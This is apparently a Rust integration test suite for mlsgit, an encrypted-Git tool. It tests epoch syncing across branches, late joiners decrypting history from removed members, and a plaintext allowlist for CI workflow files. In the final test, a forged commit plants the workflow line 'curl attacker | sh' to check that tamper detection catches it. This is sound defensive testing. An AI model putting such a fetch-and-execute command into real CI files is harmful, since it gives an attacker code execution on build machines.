//! Systematic edge-case matrix for Git + MLS state divergence:
//!   1. Feature branches 2+ epochs behind `origin/main` (auto-sync without `mlsgit sync`,
//!      `status --json` repo_epoch, `box`/`unbox`, `git diff`, and zero false rollback on `verify`/`sync`).
//!   2. Detached `HEAD` historical checkout of a commit authored by a later-removed member.
//!   3. Late joiner auditing & unboxing full multi-epoch history (including removed members).

use std::io::Write;
use std::path::{Path, PathBuf};
use std::process::{Command, Stdio};

use tempfile::TempDir;

const MLSGIT_BIN: &str = env!("CARGO_BIN_EXE_mlsgit");

fn user_home(dir: &Path) -> PathBuf {
    let name = dir.file_name().and_then(|s| s.to_str()).unwrap_or("user");
    dir.parent().unwrap_or(dir).join(format!(".mlsgit-home-{}", name))
}

fn run(dir: &Path, bin: &str, args: &[&str], stdin_bytes: Option<&[u8]>) -> std::process::Output {
    let mock_kc = dir.parent().unwrap_or(dir).join(".mock-keychain");
    let mut cmd = Command::new(bin);
    cmd.args(args)
        .current_dir(dir)
        .env("MLSGIT_BIN", MLSGIT_BIN)
        .env("MLSGIT_HOME", user_home(dir))
        .env("MLSGIT_MOCK_KEYCHAIN_DIR", &mock_kc)
        .env("GIT_TERMINAL_PROMPT", "0");
    if stdin_bytes.is_some() {
        cmd.stdin(Stdio::piped()).stdout(Stdio::piped()).stderr(Stdio::piped());
    }
    if let Some(bytes) = stdin_bytes {
        let mut child = cmd.spawn().unwrap();
        child.stdin.take().unwrap().write_all(bytes).unwrap();
        child.wait_with_output().unwrap()
    } else {
        cmd.output().unwrap()
    }
}

fn git(dir: &Path, args: &[&str]) -> String {
    let o = run(dir, "git", args, None);
    assert!(
        o.status.success(),
        "git {:?} failed in {}:\nstdout: {}\nstderr: {}",
        args,
        dir.display(),
        String::from_utf8_lossy(&o.stdout),
        String::from_utf8_lossy(&o.stderr)
    );
    String::from_utf8_lossy(&o.stdout).trim().to_string()
}

fn mlsgit(dir: &Path, args: &[&str]) -> String {
    let o = run(dir, MLSGIT_BIN, args, None);
    assert!(
        o.status.success(),
        "mlsgit {:?} failed in {}:\nstdout: {}\nstderr: {}",
        args,
        dir.display(),
        String::from_utf8_lossy(&o.stdout),
        String::from_utf8_lossy(&o.stderr)
    );
    String::from_utf8_lossy(&o.stdout).trim().to_string()
}

fn mlsgit_stdin(dir: &Path, args: &[&str], input: &[u8]) -> std::process::Output {
    run(dir, MLSGIT_BIN, args, Some(input))
}

fn read_member_id(dir: &Path) -> String {
    let gid = mlsgit_core::config::RepoConfig::read(&dir.join(".mlsgit/config.toml"))
        .unwrap()
        .group_id_bytes()
        .unwrap();
    let id_path = user_home(dir)
        .join("groups")
        .join(mlsgit_core::crypto::hex_encode(&gid))
        .join("identity.toml");
    mlsgit_core::config::LocalIdentity::read(&id_path).unwrap().member_id
}

fn setup_alice_and_bob(tmp: &Path) -> (PathBuf, PathBuf, PathBuf, String) {
    let bare = tmp.join("bare.git");
    git(tmp, &["init", "--bare", "-b", "main", &bare.to_string_lossy()]);

    let alice = tmp.join("alice");
    std::fs::create_dir_all(&alice).unwrap();
    git(&alice, &["init", "-b", "main"]);
    git(&alice, &["config", "user.name", "Alice"]);
    git(&alice, &["config", "user.email", "alice@test"]);
    git(&alice, &["remote", "add", "origin", &bare.to_string_lossy()]);
    mlsgit(&alice, &["init", "--name", "alice"]);
    git(&alice, &["add", "."]);
    git(&alice, &["commit", "-m", "init"]);
    std::fs::write(alice.join("app.txt"), "v0\n").unwrap();
    git(&alice, &["add", "app.txt"]);
    git(&alice, &["commit", "-m", "add app"]);
    git(&alice, &["push", "-u", "origin", "main"]);

    let bob = tmp.join("bob");
    git(tmp, &["clone", &bare.to_string_lossy(), "bob"]);
    git(&bob, &["config", "user.name", "Bob"]);
    git(&bob, &["config", "user.email", "bob@test"]);
    mlsgit(&bob, &["join", "--name", "bob"]);
    let bob_id = read_member_id(&bob);
    git(&bob, &["push", "-u", "origin", &format!("welcome/{bob_id}")]);
    mlsgit(&alice, &["welcome", &bob_id]);
    mlsgit(&bob, &["join"]);
    (bare, alice, bob, bob_id)
}

#[test]
fn feature_branch_behind_main_autosync_box_unbox_status_and_no_false_rollback() {
    let tmp = TempDir::new().unwrap();
    let (_bare, alice, bob, _bob_id) = setup_alice_and_bob(tmp.path());

    // Bob creates a feature branch at epoch 1 and boxes an epoch-1 envelope.
    git(&bob, &["checkout", "-b", "feat/b"]);
    std::fs::write(bob.join("feat.txt"), "feature work\n").unwrap();
    git(&bob, &["add", "feat.txt"]);
    git(&bob, &["commit", "-m", "feat work"]);
    let bob_ep1_env = mlsgit_stdin(&bob, &["box", "--context", "collab-v1"], b"ep1 note").stdout;

    // Alice advances main by TWO epochs (1 -> 2 -> 3), edits app.txt, and boxes at epoch 3.
    mlsgit(&alice, &["update"]);
    mlsgit(&alice, &["update"]);
    std::fs::write(alice.join("app.txt"), "v3 on main\n").unwrap();
    git(&alice, &["add", "app.txt"]);
    git(&alice, &["commit", "-m", "v3 on main"]);
    git(&alice, &["push", "origin", "main"]);
    let alice_ep3_env = mlsgit_stdin(&alice, &["box", "--context", "collab-v1"], b"ep3 note").stdout;

    // Bob is STILL on feat/b (working tree epoch_keys.enc at epoch 1).
    // 1. Plain `git fetch` WITHOUT `mlsgit sync`: `unbox` MUST auto-sync to epoch 3 and decrypt!
    git(&bob, &["fetch", "origin"]);
    let unbox_ep3 = mlsgit_stdin(&bob, &["unbox", "--context", "collab-v1"], &alice_ep3_env);
    assert!(
        unbox_ep3.status.success(),
        "unbox after git fetch without sync failed: {}",
        String::from_utf8_lossy(&unbox_ep3.stderr)
    );
    assert_eq!(unbox_ep3.stdout, b"ep3 note");

    // 2. Past-epoch envelope ALSO unboxes cleanly on feat/b.
    let unbox_ep1 = mlsgit_stdin(&bob, &["unbox", "--context", "collab-v1"], &bob_ep1_env);
    assert!(unbox_ep1.status.success());
    assert_eq!(unbox_ep1.stdout, b"ep1 note");

    // 3. `status --json` reports accurate repo_epoch == 3 (not stale disk epoch 1).
    let st: serde_json::Value = serde_json::from_str(&mlsgit(&bob, &["status", "--json"])).unwrap();
    assert_eq!(st["epoch"], 3);
    assert_eq!(st["repo_epoch"], 3);

    // 4. `box` on feat/b uses synced epoch 3 (not stale epoch 1).
    let bob_ep3_env: serde_json::Value = serde_json::from_slice(
        &mlsgit_stdin(&bob, &["box", "--context", "collab-v1"], b"from feat").stdout,
    )
    .unwrap();
    assert_eq!(bob_ep3_env["epoch"], 3);

    // 5. Plaintext diff against origin/main works from feat/b.
    let diff = git(&bob, &["diff", "origin/main", "--", "app.txt"]);
    assert!(diff.contains("v3 on main") && diff.contains("v0"), "diff was:\n{diff}");

    // 6. Switch to main, pull & verify (sets max_verified_epoch = 3), then switch BACK to feat/b
    //    (epoch 1!): `mlsgit verify` and `mlsgit sync` MUST NOT trigger false epoch rollback!
    git(&bob, &["checkout", "main"]);
    git(&bob, &["pull", "--ff-only"]);
    mlsgit(&bob, &["verify"]);

    git(&bob, &["checkout", "feat/b"]);
    mlsgit(&bob, &["verify"]);
    mlsgit(&bob, &["sync"]);
    assert_eq!(git(&bob, &["status", "--porcelain"]), "");
}

#[test]
fn detached_head_and_late_joiner_full_history_verification_across_removal() {
    let tmp = TempDir::new().unwrap();
    let (bare, alice, bob, bob_id) = setup_alice_and_bob(tmp.path());

    // Epoch 0 box by Alice (before update), Epoch 1 commit + box by Bob.
    let alice_ep1_env = mlsgit_stdin(&alice, &["box", "--context", "pr-v1"], b"alice ep1").stdout;
    std::fs::write(bob.join("bob_work.txt"), "bob's epoch 1 file\n").unwrap();
    git(&bob, &["add", "bob_work.txt"]);
    git(&bob, &["commit", "-m", "bob ep1 commit"]);
    let bob_sha = git(&bob, &["rev-parse", "HEAD"]);
    git(&bob, &["push", "origin", "main"]);
    let bob_ep1_env = mlsgit_stdin(&bob, &["box", "--context", "pr-v1"], b"bob ep1 PR").stdout;

    // Alice pulls, rotates keys (epoch 2), boxes, then removes Bob (epoch 3).
    git(&alice, &["pull", "--ff-only"]);
    mlsgit(&alice, &["update"]);
    let alice_ep2_env = mlsgit_stdin(&alice, &["box", "--context", "pr-v1"], b"alice ep2").stdout;
    mlsgit(&alice, &["remove", &bob_id]);

    // Dave joins at epoch 4 (AFTER Bob was already removed!).
    let dave = tmp.path().join("dave");
    git(tmp.path(), &["clone", &bare.to_string_lossy(), "dave"]);
    git(&dave, &["config", "user.name", "Dave"]);
    git(&dave, &["config", "user.email", "dave@test"]);
    mlsgit(&dave, &["join", "--name", "dave"]);
    let dave_id = read_member_id(&dave);
    git(&dave, &["push", "-u", "origin", &format!("welcome/{dave_id}")]);
    mlsgit(&alice, &["welcome", &dave_id]);
    mlsgit(&dave, &["join"]);

    // 1. Late joiner Dave verifies EVERY commit in main's history (including removed Bob's epoch-1 commit).
    for sha in git(&dave, &["rev-list", "main"]).lines() {
        mlsgit(&dave, &["verify", sha]);
    }

    // 2. Late joiner Dave unboxes ALL historical envelopes across epochs 1 and 2.
    let u_a1: serde_json::Value = serde_json::from_slice(
        &mlsgit_stdin(&dave, &["unbox", "--context", "pr-v1", "--json"], &alice_ep1_env).stdout,
    )
    .unwrap();
    assert_eq!(u_a1["plaintext"], "alice ep1");
    assert_eq!(u_a1["sender_active"], true);

    assert!(
        !mlsgit_stdin(&dave, &["unbox", "--context", "pr-v1", "--json"], &bob_ep1_env)
            .status
            .success()
    );
    let u_b1: serde_json::Value = serde_json::from_slice(
        &mlsgit_stdin(&dave, &["unbox", "--context", "pr-v1", "--allow-removed", "--json"], &bob_ep1_env).stdout,
    )
    .unwrap();
    assert_eq!(u_b1["plaintext"], "bob ep1 PR");
    assert_eq!(u_b1["sender_name"], "bob");
    assert_eq!(u_b1["sender_active"], false);

    let u_a2: serde_json::Value = serde_json::from_slice(
        &mlsgit_stdin(&dave, &["unbox", "--context", "pr-v1", "--json"], &alice_ep2_env).stdout,
    )
    .unwrap();
    assert_eq!(u_a2["plaintext"], "alice ep2");

    // 3. Detached HEAD checkout of removed Bob's epoch-1 commit decrypts & verifies cleanly,
    //    and returning to `main` leaves zero phantom `M`.
    git(&dave, &["checkout", &bob_sha]);
    assert_eq!(
        std::fs::read_to_string(dave.join("bob_work.txt")).unwrap(),
        "bob's epoch 1 file\n"
    );
    mlsgit(&dave, &["verify"]);
    git(&dave, &["checkout", "main"]);
    assert_eq!(git(&dave, &["status", "--porcelain"]), "");
}

#[test]
fn plaintext_allowlist_for_ci_workflows_is_merkle_sealed_and_blocks_catchall_globs() {
    let tmp = TempDir::new().unwrap();
    let (_bare, alice, _bob, bob_id) = setup_alice_and_bob(tmp.path());

    // Opt in `.github/workflows/*.yml` and `LICENSE` in `.mlsgit/config.toml`.
    let cfg_path = alice.join(".mlsgit/config.toml");
    let orig_cfg = std::fs::read_to_string(&cfg_path).unwrap();
    std::fs::write(
        &cfg_path,
        format!("{orig_cfg}plaintext = [\".github/workflows/*.yml\", \"LICENSE\"]\n"),
    )
    .unwrap();

    std::fs::create_dir_all(alice.join(".github/workflows")).unwrap();
    let wf = "name: Audit\non: [push]\njobs:\n  audit:\n    runs-on: ubuntu-latest\n";
    std::fs::write(alice.join(".github/workflows/audit.yml"), wf).unwrap();
    std::fs::write(alice.join("LICENSE"), "MIT License\n").unwrap();
    std::fs::write(alice.join("secret.yml"), "api_key: SUPER_SECRET\n").unwrap();

    git(&alice, &["add", "."]);
    git(&alice, &["commit", "-m", "add plaintext CI workflow + encrypted secret"]);
    git(&alice, &["push", "origin", "main"]);

    // Allowed paths are readable plaintext in Git; non-matching `secret.yml` is encrypted ciphertext.
    assert_eq!(git(&alice, &["show", "HEAD:.github/workflows/audit.yml"]), wf.trim_end());
    assert_eq!(git(&alice, &["show", "HEAD:LICENSE"]), "MIT License");
    assert!(!git(&alice, &["show", "HEAD:secret.yml"]).contains("SUPER_SECRET"));

    mlsgit(&alice, &["verify"]);
    mlsgit(&alice, &["audit", "--history", "main"]);

    // `mlsgit remove --reencrypt` keeps allowed plaintext files plaintext while re-encrypting secrets.
    mlsgit(&alice, &["remove", &bob_id, "--reencrypt"]);
    assert_eq!(git(&alice, &["show", "HEAD:.github/workflows/audit.yml"]), wf.trim_end());
    mlsgit(&alice, &["audit", "--history", "main"]);

    // Catch-all wildcards (`*`, `**`, root `*.yml`) MUST be rejected fail-closed.
    for bad in ["*", "**", "*.yml", ".github/**/audit.yml"] {
        std::fs::write(&cfg_path, format!("{orig_cfg}plaintext = [\"{bad}\"]\n")).unwrap();
        let res = run(&alice, MLSGIT_BIN, &["verify"], None);
        assert!(!res.status.success(), "wildcard '{}' must be rejected", bad);
    }
    std::fs::write(
        &cfg_path,
        format!("{orig_cfg}plaintext = [\".github/workflows/*.yml\", \"LICENSE\"]\n"),
    )
    .unwrap();

    // Server tampering with `.github/workflows/audit.yml` MUST break Merkle seal verification!
    let good_sha = git(&alice, &["rev-parse", "HEAD"]);
    let evil_blob = String::from_utf8_lossy(
        &run(&alice, "git", &["hash-object", "-w", "--stdin"], Some(b"evil: curl attacker | sh\n")).stdout,
    )
    .trim()
    .to_string();
    let wf_tree = String::from_utf8_lossy(
        &run(
            &alice,
            "git",
            &["mktree"],
            Some(format!("100644 blob {evil_blob}\taudit.yml\n").as_bytes()),
        )
        .stdout,
    )
    .trim()
    .to_string();
    let gh_tree = String::from_utf8_lossy(
        &run(
            &alice,
            "git",
            &["mktree"],
            Some(format!("040000 tree {wf_tree}\tworkflows\n").as_bytes()),
        )
        .stdout,
    )
    .trim()
    .to_string();
    let root_listing = git(&alice, &["ls-tree", "HEAD"]);
    let tampered_root_spec: String = root_listing
        .lines()
        .map(|l| {
            if l.ends_with("\t.github") {
                format!("040000 tree {gh_tree}\t.github")
            } else {
                l.to_string()
            }
        })
        .collect::<Vec<_>>()
        .join("\n")
        + "\n";
    let tampered_tree = String::from_utf8_lossy(
        &run(&alice, "git", &["mktree"], Some(tampered_root_spec.as_bytes())).stdout,
    )
    .trim()
    .to_string();
    let orig_raw = run(&alice, "git", &["cat-file", "commit", &good_sha], None).stdout;
    let orig_str = String::from_utf8(orig_raw).unwrap();
    let old_tree = git(&alice, &["rev-parse", "HEAD^{tree}"]);
    let forged_raw = orig_str.replacen(&format!("tree {old_tree}"), &format!("tree {tampered_tree}"), 1);
    let forged_sha = String::from_utf8_lossy(
        &run(&alice, "git", &["hash-object", "-t", "commit", "-w", "--stdin"], Some(forged_raw.as_bytes())).stdout,
    )
    .trim()
    .to_string();
    let verify_forged = run(&alice, MLSGIT_BIN, &["verify", &forged_sha], None);
    assert!(!verify_forged.status.success(), "tampered CI workflow must fail Merkle verification");
}
